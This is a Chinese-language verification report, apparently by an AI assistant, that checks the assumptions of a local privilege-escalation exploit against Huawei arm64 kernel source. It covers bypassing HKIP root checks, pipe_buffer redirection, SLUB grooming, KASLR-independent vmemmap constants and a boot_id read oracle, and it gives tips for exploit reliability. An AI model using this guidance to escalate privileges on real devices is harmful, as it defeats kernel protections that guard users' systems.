| `work/diag/progress-B.md:212` | "`kcalloc(256,40)=10240B` ⇒ kmalloc-16k（order-3 slab，2×16 KiB 对象）… 哪个 pipe 拿哪个由 `SLAB_FREELIST_RANDOM` 决定" | **错**。不是 slab，没有 freelist，也就没有 `SLAB_FREELIST_RANDOM` 参与；placement 由 buddy 决定 |
| `work/diag/progress-B.md:57`、`work/diag/progress-A.md:409`、`notes/PLAN-VMEMMAP-PIPE-LEAK.md` 相关句 | 同上"kmalloc-16k" | 同上 |
| `notes/REFERENCE-TABLE.md:309` | "`pipe->bufs` 大小 16×40=640 → kmalloc-1k" | **这条是对的**（640 ≤ 8192，真的进 slab） |

我原文那句"`notes/BPF-READBACK.md:44,69` 与 `work/diag/progress-B.md:212` 的
'kmalloc-16k = order-3、2 对象' **成立**"是**错的**——
**这两个文档的该结论本身就是错的，而且它就是本项目一路错下来的源头。**
（`exploit/tools/ghostlock.c:218-238` 的现行注释已经把这段历史记为
"The original version gated the redirect on 'how many new kmalloc-16k slabs the resize created';
that cache does not exist, so the gate read -1 on every run and S2 was fail-closed 12/12"，
与本节的核实一致。）

---

#### 3b【成立】`pipe_write` merge 分支条件

`fs/pipe.c:396-416`：

```c
	/* We try to merge small writes */
	chars = total_len & (PAGE_SIZE-1); /* size of the last buffer */
	if (pipe->nrbufs && chars != 0) {
		int lastbuf = (pipe->curbuf + pipe->nrbufs - 1) &
							(pipe->buffers - 1);
		struct pipe_buffer *buf = pipe->bufs + lastbuf;
		int offset = buf->offset + buf->len;

		if (buf->ops->can_merge && offset + chars <= PAGE_SIZE) {
			ret = pipe_buf_confirm(pipe, buf);
			if (ret)
				goto out;

			ret = copy_page_from_iter(buf->page, offset, chars, from);
			...
			buf->len += ret;
```

- `chars == 0`（即 `total_len` 是 4096 的整数倍）⇒ 跳过 merge，走 append。这正是
  `glstage.c:41-47` 第 1 步 "write 4096 让 append 一个 FULL buffer" 的依据。**成立。**
- `offset + chars > PAGE_SIZE` ⇒ 也跳过 merge，走 append（不会越界）。**偏置必须在 [1,4092]。**
  `glstage.c:129-133` 的 `off<1 || off>4092` 检查与源码一致。
- `anon_pipe_buf_ops.can_merge = 1`（`fs/pipe.c:237-243`），`confirm = generic_pipe_buf_confirm`
  恒返回 0（`fs/pipe.c:216-221`）⇒ merge 分支不会被 `confirm` 挡。**成立。**
- 但 `packet_pipe_buf_ops`（`fs/pipe.c:250-256`）与 `anon_pipe_buf_nomerge_ops`（`:245-249`）
  的 `can_merge = 0`：若 pipe 是 `O_DIRECT`（packet 模式，`is_packetized()`）或被 `pipe_buf_mark_unmergeable()`
  标过，**merge 分支直接不成立**。`gl_bytezero` 依赖普通 pipe，这一点需在设备上确认 pipe 不是 packetized。

#### 3c【部分不成立】`anon_pipe_buf_release` 的 put_page

`fs/pipe.c:129-142`：

```c
static void anon_pipe_buf_release(struct pipe_inode_info *pipe,
				  struct pipe_buffer *buf)
{
	struct page *page = buf->page;

	/*
	 * If nobody else uses this page, and we don't already have a
	 * temporary page, let's keep track of it as a one-deep
	 * allocation cache. (Otherwise just release our reference to it)
	 */
	if (page_count(page) == 1 && !pipe->tmp_page)
		pipe->tmp_page = page;
	else
		put_page(page);
}
```

任务描述写"`anon_pipe_buf_release` 的 `put_page`"，**实际是条件性的**：`page_count(page)==1 && !tmp_page`
时**不** `put_page`，而是缓存进 `pipe->tmp_page`。`put_page` 只在否则分支。

但这**不削弱**"被改过的 pipe 不能关"的纪律：
`free_pipe_info()`（`fs/pipe.c:690-705`）里有

```c
	for (i = 0; i < pipe->buffers; i++) {
		struct pipe_buffer *buf = pipe->bufs + i;
		if (buf->ops)
			pipe_buf_release(pipe, buf);
	}
	if (pipe->tmp_page)
		__free_page(pipe->tmp_page);       /* ← tmp_page 直接还 buddy */
	kfree(pipe->bufs);
	kfree(pipe);
```

即：`buf->page` 指向内核页时，`release` 要么 `put_page()` 内核页（掉 refcount、可能置零释放），
要么把它塞进 `tmp_page` 然后 `__free_page()`——**两条路都会让内核页被还回 buddy**。
`notes/PLAN-VMEMMAP-PIPE-LEAK.md:175-178` 的结论（会把 SLUB 页还 buddy、覆盖 `page->private@0x30`/`slab_cache`）
**成立**；只是机制描述要改成"`release` 的条件释放 + `free_pipe_info` 的 `__free_page(tmp_page)`"。

---

### 4. HKIP

#### 4a【成立】`pid == 0` 直接放行

`include/linux/hisi/hkip.h:55-61`：

```c
static inline bool hkip_get_task_bit(const u8 *bits, struct task_struct *task,
					bool def_value)
{
	pid_t pid = task_pid_nr(task);
	if (pid != 0)
		return hkip_get_bit(bits, pid, PID_MAX_DEFAULT);
	return def_value;
}
```

`drivers/hisi/hhee/hkip/critdata.c:57-79`：

```c
int hkip_check_uid_root(void)
{
	const struct cred *creds = NULL;

	if (hkip_get_current_bit(hkip_uid_root_bits, true)) {   /* ← def_value = true */
		return 0;
	}
	...
	creds = (struct cred *)current_cred();
	if (unlikely(hkip_compute_uid_root(creds) ||
			uid_eq(creds->fsuid, GLOBAL_ROOT_UID))) {
		pr_alert("UID root escalation!\n");
		force_sig(SIGKILL, current);
		return -EPERM;
	}
	return 0;
}
```

`task_pid_nr(tsk)` = `tsk->pid`（`include/linux/sched.h:1698-1701`）。
⇒ `task->pid == 0` 时 `hkip_get_current_bit(..., true) == true` ⇒ **直接 return 0，不清 cred、不 SIGKILL**。
**断言成立**（`notes/EVIDENCE.md:616-631` 与 `notes/PLAN-VMEMMAP-PIPE-LEAK.md:274-278` 一致）。

`PID_MAX_DEFAULT = 0x8000`（`include/linux/threads.h:28`，`CONFIG_BASE_SMALL=0`，`config:376`），
位图 `ALIGN(DIV_ROUND_UP(0x8000,8), PAGE_SIZE) = ALIGN(4096,4096) = 4096` 字节 = 1 页
（`critdata.c:19-21` 的 `DEFINE_HKIP_BITS`）。`hkip_get_bit()` 取 `bits[pos/8]` 的 `1<<(pos%8)`
（`hkip.h:32-36`）⇒ 位图布局与 `exploit/tools/ghostlock.c:4755` 的 `byte = pid/8` 一致。

**重要补充（决定"位图页只读+监控"这条是否成立）**：
`critdata.c:25-33, 154-157`：

```c
static int __init hkip_register_bits(u8 *base, size_t size)
{
	unsigned long addr = (unsigned long)(uintptr_t)base;
	BUG_ON((addr | size) & ~PAGE_MASK);
	if (hkip_hvc3(HKIP_HVC_ROWM_REGISTER, addr, size))
		return -ENOTSUPP;
	return 0;
}
...
	hkip_register_bits(hkip_uid_root_bits, sizeof (hkip_uid_root_bits));
```

`include/linux/hisi/hhee_prmem.h:19` `#define HKIP_HVC_ROWM_REGISTER 0xC6001040`。
`hkip_hvc3` 在 `drivers/hisi/hhee/hkip/hvc.S:21-27`：

```asm
alternative_if_not ARM64_HAS_HHEE
	b	hkip_hvc_dispatch
alternative_else
	hvc	#0
alternative_endif
	ret
```

静态构建只编进 `b hkip_hvc_dispatch`，**运行期由 alternatives 改写成 `hvc #0`**。
两条路的结果不同：

- 有 HHEE（真机）：`hvc #0` → EL3 的 HKIP 服务，页被标成 **ROWM（read-only + write-monitored）**，
  内核直接 `*bits = ...` 会陷入 → 这支持 "位图页只读+监控" 的结论。
- 无 HHEE（QEMU，`-cpu … hhee_enable=false`）：`hkip_hvc_dispatch()`（`rodata.c:15-50`）里
  `if (hhee_is_present()) arm_smccc_hvc(...)` 为假，落到本地 `switch`；`hkip.c` 里
  `case HKIP_HVC_ROWM_SET_BIT` 有实现，而 **`HKIP_HVC_ROWM_REGISTER` 落到 `default: return ENOTSUPP`**
  ⇒ `hkip_register_bits()` 返回 `-ENOTSUPP`，页**没有**被保护，`gl_bytezero` 直接写位图在 QEMU 可用。
- 本树 `CONFIG_HHEE=y`（`config:5524`）且 `CONFIG_UEFI_HHEE` **未开**（`config:5526`），
  所以 `critdata.c` / `rodata.c` 都被编进去（`hkip/Makefile:1-6`）。真机走 HHEE 分支，
  `hkip_hvc_dispatch` 因为 `hhee_is_present()` 为真也会转成 SMC/HVC，**不会**走本地 `default`。

⇒ **"真机上直接写位图页不可行、必须走字节写路径"这个判断成立**（前提是 `ARM64_HAS_HHEE` 在设备上被置位，
即 `hhee` 真在跑）。

#### 4b【成立】UID + GID 两道检查

`drivers/hisi/hhee/hkip/critdata.c:120-123`：

```c
int hkip_check_xid_root(void)
{
	return hkip_check_uid_root() ?: hkip_check_gid_root();
}
```

调用点（全部实测）：

```
$ grep -rn "hkip_check_xid_root\|hkip_check_uid_root" --include=*.c --include=*.h .
./fs/namei.c:305:		unlikely(hkip_check_uid_root()))
./security/commoncap.c:84:	if (unlikely(hkip_check_uid_root()))
./kernel/cred.c:433:	if (unlikely(hkip_check_xid_root()))
./kernel/fork.c:1758:	retval = hkip_check_xid_root();
```

`notes/PLAN-VMEMMAP-PIPE-LEAK.md:278-280` 列的 7 个检查点（`fs/namei.c:305/309`、
`cred.c:433`、`cred.c:696`、`fork.c:1758`、`fork.c:2018`、`commoncap.c:84`、`uaccess.h:50`）
**全部核实一致**（`cred.c:696 = hkip_update_xid_root(new)`、`fork.c:2018 = hkip_init_task(p)`、
`arch/arm64/include/asm/uaccess.h:43-50` 的 `hkip_get_fs/hkip_set_fs`）。

---

### 5. drivers/char/random.c：boot_id 的类型/长度/读路径

`drivers/char/random.c:2120`：

```c
static char sysctl_bootid[16];
```

`drivers/char/random.c:2216-2222`：

```c
	{
		.procname	= "boot_id",
		.data		= &sysctl_bootid,
		.maxlen		= 16,
		.mode		= 0444,
		.proc_handler	= proc_do_uuid,
	},
```

`random_table[]` 起始于 `:2177`，顺序为 poolsize(0)/entropy_avail(1)/read_wakeup_threshold(2)/
write_wakeup_threshold(3)/urandom_min_reseed_secs(4)/**boot_id(5)** ⇒ **`random_table[5]` 成立**
（与 `notes/DEVICE.md:72` 一致）。`struct ctl_table`（`include/linux/sysctl.h:117-128`）字段：
`procname(0) data(8) maxlen(0x10) mode(0x14) child(0x18) proc_handler(0x20) poll(0x28) extra1(0x30) extra2(0x38)`
⇒ `sizeof == 0x40`，`.data` 在 `+0x08` ⇒ `random_table + 5*0x40 + 0x08 = random_table + 0x148`。
**`notes/DEVICE.md:73` 的 `+0x148` 成立。**
（注：`struct ctl_table` 带 `__randomize_layout`，但 `config:321 # CONFIG_GCC_PLUGINS is not set`
⇒ `include/linux/compiler-gcc.h:257-260` 的 `RANDSTRUCT_PLUGIN` 分支不生效，
`compiler_types.h:238` 把它定义为 `__designated_init`，**顺序不变**，上面的偏移成立。）

`drivers/char/random.c:2132-2157`：

```c
static int proc_do_uuid(struct ctl_table *table, int write,
			void __user *buffer, size_t *lenp, loff_t *ppos)
{
	struct ctl_table fake_table;
	unsigned char buf[64], tmp_uuid[16], *uuid;

	uuid = table->data;
	if (!uuid) {
		uuid = tmp_uuid;
		generate_random_uuid(uuid);
	} else {
		static DEFINE_SPINLOCK(bootid_spinlock);

		spin_lock(&bootid_spinlock);
		if (!uuid[8])                          /* ← 读 uuid[8] */
			generate_random_uuid(uuid);    /* ← 会写 uuid[0..15]，16 字节 */
		spin_unlock(&bootid_spinlock);
	}

	sprintf(buf, "%pU", uuid);                 /* ← 读 uuid[0..15] */
	fake_table.data = buf;
	fake_table.maxlen = sizeof(buf);
	return proc_dostring(&fake_table, write, buffer, lenp, ppos);
}
```

⇒ 读路径**恰好读 16 字节**（`%pU` 见 `lib/vsprintf.c:1306-1340`，循环 `i<16`，`uuid_index[16]={0..15}` 见
`lib/uuid.c:30`，即按原序打印成 `xxxxxxxx-xxxx-...`），输出 36 字符文本。**断言成立。**

**项目文档没写、但影响正确性的两条副作用**：

1. `if (!uuid[8]) generate_random_uuid(uuid)` —— 当 `*(&random_table[5].data + 8) == 0`
   （即目标指针处的第 9 字节为 0）时，内核会**往目标地址写 16 字节随机数**，覆盖掉 oracle 要读的内容。
   `notes/PLAN-VMEMMAP-PIPE-LEAK.md:273-275` 只讨论了"`uuid[8]` 是 `mm->user_ns` 首字节，
   恒 0x10 ⇒ 不触发"，**这是对 `mm->owner` 这一个目标成立的特例**；
   换成别的目标（例如 `task->cred`）就未必。建议在 oracle 代码里加一条断言/注释：
   "目标 +8 处的首字节必须非 0，否则 oracle 会自毁"。
2. `proc_do_uuid` 对 `write` 也走同一条路径（`table->mode = 0444` 挡住用户写，但如果 rcu/oracle
   路径有别的写入机会要留意）。

---

### 6. mm/slub.c

#### 6a【成立】`__slab_free` 的丢弃条件

`mm/slub.c:3123-3165`：

```c
		new.inuse -= cnt;
		if ((!new.inuse || !prior) && !was_frozen) {
			if (kmem_cache_has_cpu_partial(s) && !prior) {
				/*
				 * Slab was on no list before and will be
				 * partially empty
				 * We can defer the list move and instead
				 * freeze it.
				 */
				new.frozen = 1;
			} else { /* Needs to be taken off a list */
```

`mm/slub.c:3156-3174`：

```c
	if (likely(!n)) {
		if (new.frozen && !was_frozen) {
			put_cpu_partial(s, page, 1);
			stat(s, CPU_PARTIAL_FREE);
		}
		if (was_frozen)
			stat(s, FREE_FROZEN);
		return;                       /* ← was_frozen 直接返回，不进 slab_empty 判定 */
	}

	if (unlikely(!new.inuse && n->nr_partial >= s->min_partial))
		goto slab_empty;
```

⇒
- **满 slab 的第一次 free**（`!prior`）⇒ `new.frozen=1`、`n == NULL` ⇒ `put_cpu_partial(s, page, 1)` 并 return。
- **后续 free**（`was_frozen == true`）⇒ 直接 `return`，**永远到不了** `slab_empty` 判定。
- 只有"从 node partial 上摘下来"的那次 free 才可能 `!new.inuse && nr_partial >= min_partial` → `discard_slab()`。

**"同一 CPU 连续 free 同一满 slab 不会触发 discard"这个结论成立**，`exploit/tools/mm_reclaim_probe.c:1259-1275`
的注释正确（行号 2499/2828-2831 引用自 `groom_probe2.c:96-97` 也对得上：
`mm/slub.c:2499 page->next = oldpage`、`mm/slub.c:2828-2833`）。

#### 6b【成立】`put_cpu_partial` 的 drain 判据

`mm/slub.c:2462-2511`：

```c
		oldpage = this_cpu_read(s->cpu_slab->partial);

		if (oldpage) {
			pobjects = oldpage->pobjects;
			pages = oldpage->pages;
			if (drain && pobjects > s->cpu_partial) {     /* ← 严格大于 */
				...
				unfreeze_partials(s, this_cpu_ptr(s->cpu_slab));
				...
			}
		}

		pages++;
		pobjects += page->objects - page->inuse;

		page->pages = pages;
		page->pobjects = pobjects;
		page->next = oldpage;
```

- 比较用的是**加入新页之前的** `oldpage->pobjects`，且是**严格大于** ⇒ `groom_probe2.c:107-112`
  的 `G2_PREFILL` 推理（"链上已经有 N 个则本次 push 后为 N+1，再来一次就 drain"）**成立**。
- `s->cpu_partial` 的取值：`mm/slub.c:3771-3802`

```c
	if (!kmem_cache_has_cpu_partial(s))
		s->cpu_partial = 0;
	else if (s->size >= PAGE_SIZE)
		s->cpu_partial = 2;
	else if (s->size >= 1024)
		s->cpu_partial = 6;
	else if (s->size >= 256)
		s->cpu_partial = 13;
	else
		s->cpu_partial = 30;
```

⇒ `mm_struct`（size 896，`>=256`）⇒ **13**（`ghostlock.c:4174-4176` 写"896-byte object 的 13"**成立**）；
`kmalloc-1k`（1024，`>=1024`）⇒ **6**。
（`kmalloc-16k` 在本内核**不存在**（见 3a），`s->size >= PAGE_SIZE ⇒ 2` 这一档对它是空谈；
唯一真实用到的是 `kmalloc-8k`(size 8192，`>=PAGE_SIZE`) ⇒ **2**。）
`kmem_cache_has_cpu_partial(s)` = `!kmem_cache_debug(s)`（`mm/slub.c:158-163`），
`kmem_cache_debug()` = `s->flags & SLAB_DEBUG_FLAGS`（`:133-138`）；`config:6529 # CONFIG_SLUB_DEBUG_ON is not set`
⇒ 默认无 debug flags ⇒ 走 partial 链。**成立。**

#### 6c【成立】`unfreeze_partials` 也有 `min_partial` 门

`mm/slub.c:2430-2434`：

```c
		if (unlikely(!new.inuse && n->nr_partial >= s->min_partial)) {
			page->next = discard_page;
			discard_page = page;
		} else {
			add_partial(n, page, DEACTIVATE_TO_TAIL);
```

⇒ **drain 时也不能无条件丢弃**：`nr_partial < min_partial` 就退回 partial 链。
`exploit/tools/mm_reclaim_probe.c:1494-1503` 说 "`__kmem_cache_shrink()` side-steps both"
是对的，但说 "unfreeze_partials() 就会 discard" 是**不完整**的——它同样受 `min_partial` 约束。
`min_partial = ilog2(s->size)/2`（`mm/slub.c:3982`），钳在 `[MIN_PARTIAL=5, MAX_PARTIAL=10]`
（`:185,:192`、`set_min_partial():3762-3769`）⇒ `mm_struct`(896, ilog2=9) ⇒ 4 → 钳成 **5**；
`kmalloc-1k`(ilog2=10) ⇒ **5**；`kmalloc-8k`(ilog2=13) ⇒ 6。
（`kmalloc-16k` 不存在，不适用。）

#### 6d【成立】`__kmem_cache_shrink` 绕过 `min_partial`

`mm/slub.c:4336-4390`：

```c
int __kmem_cache_shrink(struct kmem_cache *s)
{
	...
	flush_all(s);                       /* 每 CPU: __flush_cpu_slab -> flush_slab + unfreeze_partials */
	for_each_kmem_cache_node(s, node, n) {
		...
		list_for_each_entry_safe(page, t, &n->partial, lru) {
			int free = page->objects - page->inuse;
			barrier();
			BUG_ON(free <= 0);
			if (free == page->objects) {
				list_move(&page->lru, &discard);
				n->nr_partial--;
			} else if (free <= SHRINK_PROMOTE_MAX)
				list_move(&page->lru, promote + free - 1);
		}
		...
		list_for_each_entry_safe(page, t, &discard, lru)
			discard_slab(s, page);
```

⇒ **确实没有任何 `min_partial` 判定**，空 slab 一律 `discard_slab()`。**成立**，
`ghostlock.c:4168-4172` 与 `mm_reclaim_probe.c:1500-1503` 的结论正确。
但**注意 `BUG_ON(free <= 0)`（:4369）**：若 `page->inuse` 被我们的写原语搞成 0 而
`objects` 也被改，会 `brk`。`gl_bytezero` 改的是 `pipe_buffer.page`，不直接碰 `page->inuse`，
风险低；但如果 redirect 后的 pipe 页正好是 SLUB 页并在 shrink 期间被 `free_pipe_info` 还回，
`inuse` 计数会不一致。**建议在 shrink 之前不要 close 任何被改过的 pipe。**

sysfs 权限：`mm/slub.c:5738-5747` `shrink_store()` 只在 `buf[0]=='1'` 时 `kmem_cache_shrink()`；
`SLAB_ATTR(shrink)` 用 `__ATTR(_name, 0600, ...)`（`mm/slub.c:5353-5355`）⇒ **0600，uid 2000 不可写**。
`ghostlock.c:4172-4176` 说 "mode 0200" 略有出入（是 0600，属主 root），但"uid 2000 用不了"的结论**成立**。

#### 6e【补充】`___slab_alloc` 的 `c->page` 复查

`mm/slub.c:2828-2833`：

```c
	if (slub_percpu_partial(c)) {
		page = c->page = slub_percpu_partial(c);
		slub_set_percpu_partial(c, page);
		stat(s, CPU_PARTIAL_ALLOC);
		goto redo;
	}
```

`slub_percpu_partial(c)` = `(c)->partial`（`include/linux/slub_def.h:61`），
`slub_set_percpu_partial(c, p)` 把 `c->partial` 设为 `p->next`（`:65`）。⇒ **摘链头**。
**`notes/OPEN-PROBLEMS.md:515,524,575,611` 的"摘链窗口"结论成立**：
`unfreeze_partials()` 放锁后，`acquire_slab()` 可以把该页取成 `c->page`，此后 free 走快路径、
`inuse` 不再更新，永不丢弃。

---

### 7. arch/arm64/memory.h：`virt_to_page` / `__virt_to_pgoff` 是否编译期常量

`arch/arm64/include/asm/memory.h:328-341`：

```c
#ifdef CONFIG_SPARSEMEM_VMEMMAP
#define __virt_to_pgoff(kaddr)	(((u64)(kaddr) & ~PAGE_OFFSET) / PAGE_SIZE * sizeof(struct page))
#define __page_to_voff(kaddr)	(((u64)(kaddr) & ~VMEMMAP_START) * PAGE_SIZE / sizeof(struct page))

#define page_to_virt(page)	((void *)((__page_to_voff(page)) | PAGE_OFFSET))
#define virt_to_page(vaddr)	((struct page *)((__virt_to_pgoff(vaddr)) | VMEMMAP_START))
```

`CONFIG_SPARSEMEM_VMEMMAP=y`（`config:668`）、`CONFIG_ARM64_VA_BITS=39`（`config:622`）、
`CONFIG_ARM64_4K_PAGES=y`（`config:617`）、`STRUCT_PAGE_MAX_SHIFT=6`（`memory.h:51`）。
`PAGE_OFFSET`（`memory.h:69-70`）= `~0UL - (1<<38) + 1 = 0xffffffc000000000`，
`VMEMMAP_SIZE = 1 << (39-12-1+6) = 1 << 32`，`VMEMMAP_START = PAGE_OFFSET - VMEMMAP_SIZE = 0xffffffbf00000000`
（`memory.h:75`）。**这两个常量都是纯编译期表达式，与 KASLR 无关** ⇒ `virt_to_page()`/`page_to_virt()`
的**掩码部分**在编译期定死，且**这两条宏不需要 `memstart_addr`**。

但 `vmemmap`（`arch/arm64/include/asm/pgtable.h:39`）：

```c
#define vmemmap			((struct page *)VMEMMAP_START - (memstart_addr >> PAGE_SHIFT))
```

⇒ **`vmemmap` 的实际基址含运行期 `memstart_addr`**。而 `memstart_addr` 会被 KASLR 随机化：

`arch/arm64/kernel/kaslr.c:128-129`：

```c
	/* use the top 16 bits to randomize the linear region */
	memstart_offset_seed = seed >> 48;
```

`arch/arm64/mm/init.c:659-679`：

```c
	if (IS_ENABLED(CONFIG_RANDOMIZE_BASE)) {
		extern u16 memstart_offset_seed;
		u64 range = linear_region_size - (memblock_end_of_DRAM() - memblock_start_of_DRAM());
		if (memstart_offset_seed > 0 && range >= ARM64_MEMSTART_ALIGN) {
			range = range / ARM64_MEMSTART_ALIGN;
			memstart_addr -= ARM64_MEMSTART_ALIGN * ((range * memstart_offset_seed) >> 16);
		}
	}
```

⇒ **结论要分两半**：

- **成立部分**：`virt_to_page(v)` 的公式（`(v & ~PAGE_OFFSET)/PAGE_SIZE*64 | VMEMMAP_START`）
  是编译期常量形状。代数验证（下面这个推导我实际算过，不是想当然）：

  ```
  vmemmap(字节)                    = VMEMMAP_START - (ms >> 12)*64      /* ms = memstart_addr */
  pfn_to_page(pfn)(字节)           = VMEMMAP_START + ((pfn) - (ms>>12))*64
  pfn                              = phys >> 12                        /* __phys_to_pfn = PFN_DOWN */
  ⇒ pfn_to_page(字节)              = VMEMMAP_START + ((phys>>12) - (ms>>12))*64

  virt_to_page(v)(字节)            = VMEMMAP_START + (((phys - ms) >> 12))*64
        /* v = PAGE_OFFSET + (phys - ms)，故 (v & ~PAGE_OFFSET) = phys - ms */
  ```

  两式相等 **iff** `(phys>>12) - (ms>>12) == (phys-ms)>>12`，即 **`ms` 页对齐**。
  `memstart_addr = round_down(memblock_start_of_DRAM(), ARM64_MEMSTART_ALIGN)`
  （`arch/arm64/mm/init.c:594-595`），而 `ARM64_MEMSTART_ALIGN` 在
  `arch/arm64/include/asm/kernel-pgtable.h:112`（`CONFIG_SPARSEMEM_VMEMMAP` 且
  `ARM64_MEMSTART_SHIFT < SECTION_SIZE_BITS` 时）= `1UL << SECTION_SIZE_BITS` = `1<<30`
  （`arch/arm64/include/asm/sparsemem.h:24`，`CONFIG_HISI_LB_L3_EXTENSION` 未开）
  ⇒ **`ms` 恒 1 GiB 对齐 ⇒ 页对齐 ⇒ `virt_to_page()` 与 `pfn_to_page()` 恒等价，
  与 KASLR 是否移动 `memstart_addr` 无关。**

  （**更正我自己**：本节初稿我写的是"只要 KASLR 动了 `memstart_addr`，二者不再等价、
  `virt_to_page` 会指向错误的 page"——那是**错的**，代数上不成立。`ms` 只被
  `ARM64_MEMSTART_ALIGN` 的整数倍平移，永远页对齐，两式恒等。
  ⇒ `exploit/src/glstage.c:74-80` 的 `bz_pg()` 复刻 `virt_to_page` 形状**是安全的**，
  只要它的 `GL_BZ_PAGE_OFFSET`/`GL_BZ_VMEMMAP` 两个常量对得上运行期内核即可。）

  真正的风险只剩"**常量对不对**"：`GL_BZ_VMEMMAP` 硬编码 `0xffffffbf00000000`
  （`glstage.c:60-62`），这是 `VA_BITS=39` 的编译期值；只要设备内核也是
  `CONFIG_ARM64_VA_BITS=39`（本树 `config:622` 是），它就恒成立、与 KASLR 无关。
  `GL_BZ_PAGE_OFFSET` 硬编码 `0xffffffc000000000`（`glstage.c:57-59`）同理。
  **⇒ 这两个常量在设备上其实不需要运行期获取**（除非设备 kernel 的 `VA_BITS` 与这里不同）。

- **不成立部分**：`glstage.c:51-55` 与 `notes/PLAN-VMEMMAP-PIPE-LEAK.md` 把随机化归因于
  `CONFIG_RANDOMIZE_MEMORY`。本树 arm64 **没有这个选项**：

```
$ grep -rn "RANDOMIZE_MEMORY" . --include=Kconfig --include=*.h
./arch/x86/include/asm/page_64_types.h:46,50
./arch/x86/include/asm/pgtable.h:969
./arch/x86/include/asm/kaslr.h:7,15
./arch/x86/include/asm/pgtable_64_types.h:101,107
./arch/x86/Kconfig:2119,2136,2138
（全部是 x86）
$ grep -c "RANDOMIZE_MEMORY" arch/arm64/Kconfig mm/Kconfig
arch/arm64/Kconfig:0
mm/Kconfig:0
```

  随机化来源是 **`CONFIG_RANDOMIZE_BASE=y`（`config:775`）+ `memstart_offset_seed`**。
  **结论（设备必须在运行期取 `PAGE_OFFSET` 与 `VMEMMAP_START` 实际可用值）不变，理由要改。**
  另外工程上要额外注意：由于 `virt_to_page` 与 `pfn_to_page` 在 `memstart_addr != 0` 时不一致，
  正确做法是**用运行期 `memstart_addr` 算 `pfn` 再乘 64 加 `vmemmap`**，而不是硬套
  `GL_BZ_VMEMMAP | (off>>6)`。

（`notes/CURRENT-STATE.md:107` 已经实测 "direct map 虚拟基址每次启动随机（delta 0…253 GiB）"，
与上面的源码结论一致——那条实测正是 `memstart_addr` 随机化。）

---

### 8. fs/select.c 与 fs/proc/base.c

#### 8a【成立】`do_sys_poll` 只回写 `revents`

`fs/select.c:972-980`：

```c
	for (walk = head; walk; walk = walk->next) {
		struct pollfd *fds = walk->entries;
		int j;

		for (j = 0; j < walk->len; j++, ufds++)
			if (__put_user(fds[j].revents, &ufds->revents))
				goto out_fds;
	}
```

`struct pollfd { int fd; short events; short revents; }`（`include/uapi/asm-generic/poll.h:36-40`）
⇒ `revents` 在**偏移 6、2 字节**。**断言成立**（`work/diag/CODE-REVIEW-2026-12-14.md:62` 正确）。
`revents` 的值由 `do_pollfd()`（`fs/select.c:835`）写：`pollfd->revents = mask;`，
`mask` 经 `mask &= pollfd->events | POLLERR | POLLHUP` 过滤 ⇒ **用户可通过 `events` 控制部分位**，
但无法写入任意 8 字节。

栈上容量：`fs/select.c:937` `long stack_pps[POLL_STACK_ALLOC/sizeof(long)]`，
`POLL_STACK_ALLOC = FRONTEND_STACK_ALLOC = 256`（`include/linux/poll.h:23-25`）
⇒ `stack_pps` 256 字节，`N_STACK_PPS = (256 - sizeof(struct poll_list)) / 8`
= `(256 - 16) / 8` = **30**（`fs/select.c:925-926`；`sizeof(struct poll_list)` = 8+4+pad = 16）。
`exploit/src/geom.c:41` 的 `MAX_POLLFDS 30` 与 `notes/REFERENCE-TABLE.md:602` 的 "最多 30 个 pollfd = 240 字节"
**成立**（240 = 30×8）。
`poll()` 的 `nfds > rlimit(RLIMIT_NOFILE)` 会被拒（`fs/select.c:943-944`），校准器要注意别超。

#### 8b【成立】`proc_mem_open` 的 `mmgrab`/`mmput`

`fs/proc/base.c:849-867`：

```c
struct mm_struct *proc_mem_open(struct inode *inode, unsigned int mode)
{
	struct task_struct *task = get_proc_task(inode);
	struct mm_struct *mm = ERR_PTR(-ESRCH);

	if (task) {
		mm = mm_access(task, mode | PTRACE_MODE_FSCREDS);
		put_task_struct(task);

		if (!IS_ERR_OR_NULL(mm)) {
			/* ensure this mm_struct can't be freed */
			mmgrab(mm);
			/* but do not pin its memory */
			mmput(mm);
		}
	}

	return mm;
}
```

`include/linux/sched/mm.h:33-44`：

```c
static inline void mmgrab(struct mm_struct *mm)
{
	atomic_inc(&mm->mm_count);
}
static inline void mmdrop(struct mm_struct *mm)
{
	if (unlikely(atomic_dec_and_test(&mm->mm_count)))
		__mmdrop(mm);
}
```

`kernel/fork.c:1055-1061`：

```c
void mmput(struct mm_struct *mm)
{
	might_sleep();
	if (atomic_dec_and_test(&mm->mm_users))
		__mmput(mm);
}
```

`fs/proc/base.c:973-980`（`mem_release`）：

```c
static int mem_release(struct inode *inode, struct file *file)
{
	struct mm_struct *mm = file->private_data;
	if (mm)
		mmdrop(mm);
	return 0;
}
```

⇒ 打开 `/proc/<pid>/mem` 拿一份 `mm_count`（`mmgrab`），`mmput` 只减 `mm_users`。
**杀任务只把 `mm_users` 归零，对象仍被 `mm_count` 持有；必须 `close(fd)` 才会 `mmdrop` → `__mmdrop` → `free_mm()`。**
**断言成立**（`notes/OPEN-PROBLEMS.md:166-172` 正确），这是 S2 回收失败的主因。

---

## 未能核实项

1. **`g_hw_futex_pi_enabled` 的运行期值**（`include/chipset_common/linux/hw_pi.h:41-45`
   `is_hw_futex_pi_enabled()`）。它同时决定：
   - `__rt_mutex_start_proxy_lock()` 用 `RT_MUTEX_MIN_CHAINWALK` 还是 `FULL_CHAINWALK`
     （`rtmutex.c:1793-1798`）；
   - `task_to_waiter()` 走 `qos/vip_prio` 版本（`hw_pi.h:161-176` / `:187-202`）还是纯 prio 版本（`:214-217`）。
   本树 `CONFIG_HW_QOS_THREAD=y`（`config:476`）、`CONFIG_HUAWEI_SCHED_VIP=y`（`config:119`）、
   `CONFIG_HW_FUTEX_PI=y`（`config:254`）、`CONFIG_CPUSETS=y`（`config:188`）
   ⇒ 编进的是 `hw_pi.h:161` 分支（QOS+VIP）。**运行期值需从设备读（或从 `hw_futex_pi.c` 的初始化路径推）。**
   `notes/REFERENCE-TABLE.md:462-472` 已标注这个不确定性。
   影响：`rt_mutex_waiter_equal()` 的比较字段从 1 个（`prio`）变成 4 个
   （`qos`/`vip_prio`/`major_only`/`prio`，`hw_pi.h:194-200`），直接决定
   `exploit/src/glstage.c:394-397` 那 4 个 stamp 值能不能让 `[3]` 的不早退成立。
2. **`ARM64_HAS_HHEE` 在设备上是否被 alternatives 置位**（`hvc.S:21-27`）。静态构建只有
   `b hkip_hvc_dispatch`；真机若 HHEE 在跑则改成 `hvc #0`，位图页受 ROWM 保护。
   需要设备的 `dmesg` 或 `/sys` 侧的 hhee 状态确认（本轮只读、不连设备，未查）。
